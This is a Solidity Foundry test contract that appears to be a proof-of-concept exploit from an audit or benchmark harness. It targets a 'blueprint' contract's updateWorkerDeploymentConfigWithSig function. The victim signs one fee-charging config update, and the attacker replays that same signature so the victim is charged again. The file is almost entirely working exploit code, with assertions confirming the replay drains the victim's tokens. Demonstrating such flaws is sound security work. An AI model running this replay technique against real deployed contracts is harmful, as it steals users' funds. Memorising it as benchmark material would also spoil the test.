// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_420_L00_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xB0B;
    uint256 constant UPDATE_COST = 100e18;

    address victim;
    address attacker = address(0xBAD);
    address worker = address(0x1234);

    bytes32 proj;
    bytes32 req;

    string constant PROPOSAL = "proposal";
    string constant SERVER = "server";
    string constant UPDATED = "updatedConfig";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupProtocol();
        _createAndPickup();

        bytes memory sig = _signUpdate();

        uint256 balBefore = mockToken.balanceOf(victim);
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, UPDATED, sig
        );
        uint256 balAfterVictim = mockToken.balanceOf(victim);
        assertEq(balBefore - balAfterVictim, UPDATE_COST, "first update fee");

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, UPDATED, sig
        );
        uint256 balAfterAttack = mockToken.balanceOf(victim);
        assertEq(balAfterVictim - balAfterAttack, UPDATE_COST, "replay did not charge victim");
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAndPickup() private {
        proj = keccak256("project");
        vm.prank(victim);
        req = blueprint.createAgentWithToken(
            proj, PROPOSAL, address(0), SERVER, address(mockToken)
        );

        vm.prank(worker);
        blueprint.submitDeploymentRequest(proj, req);
    }

    function _signUpdate() private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            proj, UPDATED, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
